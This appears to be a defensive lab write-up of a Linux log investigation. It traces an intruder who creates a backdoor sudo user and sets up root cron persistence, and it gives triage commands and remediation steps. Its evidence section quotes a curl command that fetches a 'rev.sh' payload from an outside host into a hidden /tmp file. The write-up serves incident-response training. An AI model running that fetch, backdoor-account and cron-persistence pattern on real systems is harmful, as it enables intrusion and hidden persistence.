# Week 1, Day 2: Linux Privilege Escalation and Persistence Investigation

## 1. Objective
Identify unauthorized account creation, `sudo` privilege escalation, malicious payload staging, and scheduled persistence across Linux authentication and system logs.

## 2. Tools Used
* Kali Linux
* Command-line text filtering tools (`grep -E`, `grep -i`, `tail`, `ls`)
* System inspection commands (`/etc/passwd`, `/etc/cron.daily/`)

## 3. Investigation Steps
1. Checked local baseline entries in `/etc/passwd` and `/etc/cron.daily/` to observe normal system accounts and scheduled tasks.
2. Searched `sys_activity.log` for user creation, password changes, and group modifications (`useradd`, `usermod`, `passwd`).
3. Reviewed `sudo` command executions, checking working directories (`PWD`) and invoked binaries.
4. Extracted `CRON` and `crontab` activity to separate routine system jobs from recurring persistence tasks.
5. Correlated events tied to `msmith`, `sys_helper`, and `.update.sh` in chronological order.

## 4. Commands Used
* `tail -n 10 /etc/passwd`
* `sudo ls -la /etc/cron.daily/`
* `grep -E "useradd|usermod|passwd" sys_activity.log`
* `grep "sudo:" sys_activity.log`
* `grep -i "cron" sys_activity.log`
* `grep -E "msmith|sys_helper|\.update\.sh" sys_activity.log`

## 5. Evidence
* **Initial login:** `Dec 01 09:05:22 app-srv-02 sshd[4811]: Accepted password for msmith from 198.51.100.77 port 41902 ssh2`
* **Backdoor user and privilege escalation:** `useradd` created `sys_helper` (`UID=1005`, `GID=1005`, `/bin/bash`), followed by `passwd` and `usermod` adding `sys_helper` to the `sudo` group.
* **Payload download and execution prep:** `sudo` executed by `msmith` from `PWD=/tmp` ran `curl -s http://203.0.113.88/rev.sh -o /tmp/.update.sh` and `chmod +x /tmp/.update.sh`.
* **Cron persistence:** `crontab[4890]: (root) REPLACE (root)` followed by `CRON` executions of `/tmp/.update.sh` (redirecting stdout and stderr to `/dev/null`) at `09:10:01` and `09:20:01`, contrasted with routine `debian-sa1` at `09:15:01`.

## 6. Findings & Interpretation
* Account `msmith` logged in from `198.51.100.77` at `09:05:22` and immediately established a plausible-sounding `sudo`-enabled local account (`sys_helper`).
* The attacker downloaded a script (`rev.sh`) from external host `203.0.113.88` into `/tmp/.update.sh`. A leading dot hides the file from standard `ls` output and gives `.update.sh` a benign appearance.
* Root `CRON` entries for `/tmp/.update.sh` occurred at 10-minute intervals (`09:10:01` and `09:20:01`) with output suppressed, unlike legitimate `debian-sa1` (`sysstat`) jobs that check binary availability and run routine system metrics.

## 7. Recommendations & Lessons Learned
* Remove `/tmp/.update.sh`, lock or delete `sys_helper`, revoke compromised `msmith` credentials, and restore `root` crontab entries from a known-good backup.
* Block outbound traffic to `203.0.113.88` and monitor `sudo`, `useradd`, `usermod`, `crontab`, and `/tmp` execution events in centralized logging.
* Lesson learned: always verify whether payload staging IPs match login source IPs, check `PWD` and `COMMAND` fields in `sudo` logs, and inspect hidden dot-files and cron intervals during triage.
